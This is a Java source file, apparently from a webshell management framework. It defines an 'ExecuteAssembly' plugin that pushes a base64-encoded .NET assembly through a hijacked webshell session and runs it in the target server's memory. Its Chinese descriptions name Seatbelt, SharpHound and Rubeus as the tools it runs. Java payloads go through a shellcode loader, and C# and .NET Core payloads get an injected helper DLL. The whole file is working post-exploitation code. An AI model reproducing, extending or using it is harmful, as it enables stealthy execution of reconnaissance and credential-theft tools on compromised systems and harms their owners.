package core.web.plugin.impl;

import core.ApplicationContext;
import core.Encoding;
import core.imp.Payload;
import core.imp.Plugin;
import core.shell.ShellEntity;
import core.web.plugin.WebPlugin;
import core.web.session.ShellSession;
import java.io.InputStream;
import java.util.Arrays;
import java.util.Base64;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import shells.plugins.generic.ShellcodeLoader;
import util.functions;
import util.http.ReqParameter;

/**
 * Headless .NET ExecuteAssembly runner for C#, .NET Core, and Java payloads.
 */
public final class ExecuteAssemblyPlugin implements WebPlugin {

    @Override
    public String getId() {
        return "execute_assembly";
    }

    @Override
    public String getName() {
        return "内存加载 .NET 程序集 (ExecuteAssembly)";
    }

    @Override
    public String getCategory() {
        return "execution";
    }

    @Override
    public String getDescription() {
        return "在目标内存直接加载运行 C# .NET 可执行程序集 (Seatbelt / SharpHound / Rubeus 等)";
    }

    @Override
    public List<String> getSupportedPayloads() {
        return Arrays.asList("CSharpDynamicPayload", "NetCoreDynamicPayload", "JavaDynamicPayload");
    }

    @Override
    public List<Map<String, Object>> getSchemaFields() {
        return Arrays.asList(
                WebPlugin.field("assemblyBase64", ".NET 程序集 (.exe/.dll Base64)", "file_base64", "",
                        true, null, "选择本地 .NET Assembly", null),
                WebPlugin.field("commandLine", "命令行参数", "text", "",
                        false, null, "例如: -group=all", null)
        );
    }

    @Override
    public Map<String, Object> execute(ShellSession session, Map<String, Object> params) throws Exception {
        ShellEntity sh = session.ensureInitialized();
        Payload pl = sh.getPayloadModule();
        Encoding enc = Encoding.getEncoding(sh);
        String b64 = params.get("assemblyBase64") == null ? "" : String.valueOf(params.get("assemblyBase64")).trim();
        String cmdLine = params.get("commandLine") == null ? "" : String.valueOf(params.get("commandLine"));
        if (b64.isEmpty()) {
            throw new IllegalArgumentException("assemblyBase64 (or uploaded file) is required");
        }
        byte[] assemblyBytes = Base64.getDecoder().decode(b64);
        String payloadName = sh.getPayload();

        byte[] outBytes;
        if (payloadName.contains("Java")) {
            ShellcodeLoader loader = findShellcodeLoader(sh);
            outBytes = loader.runNetPe2(cmdLine, assemblyBytes, 30000);
        } else {
            boolean isNetCore = payloadName.contains("NetCore");
            String asset = isNetCore
                    ? "/shells/plugins/netcore/assets/ExecuteAssembly.dll"
                    : "/shells/plugins/csharp/assets/ExecuteAssembly.dll";
            try (InputStream in = ExecuteAssemblyPlugin.class.getResourceAsStream(asset)) {
                if (in == null) throw new IllegalStateException("Missing asset: " + asset);
                byte[] dll = functions.readInputStreamAutoClose(in);
                if (!session.ensureIncluded("ExecuteAssembly.Run", dll)) {
                    throw new IllegalStateException("Failed to include ExecuteAssembly.Run");
                }
            }
            ReqParameter rp = isNetCore ? ReqParameter.createInvokeMethodReqParameter() : ReqParameter.createParameter();
            rp.add("assemblyBytes", assemblyBytes);
            rp.add("commandLine", cmdLine);
            outBytes = pl.evalFunc("ExecuteAssembly.Run", "run", rp);
        }

        Map<String, Object> res = new LinkedHashMap<String, Object>();
        res.put("size", assemblyBytes.length);
        res.put("output", outBytes == null ? "" : enc.Decoding(outBytes));
        return res;
    }

    private static ShellcodeLoader findShellcodeLoader(ShellEntity sh) {
        Plugin[] plugins = ApplicationContext.getAllPlugin(sh.getPayload());
        if (plugins != null) {
            for (Plugin p : plugins) {
                if (p instanceof ShellcodeLoader) {
                    ShellcodeLoader loader = (ShellcodeLoader) p;
                    loader.init(sh);
                    return loader;
                }
            }
        }
        throw new UnsupportedOperationException("No ShellcodeLoader available for " + sh.getPayload());
    }
}
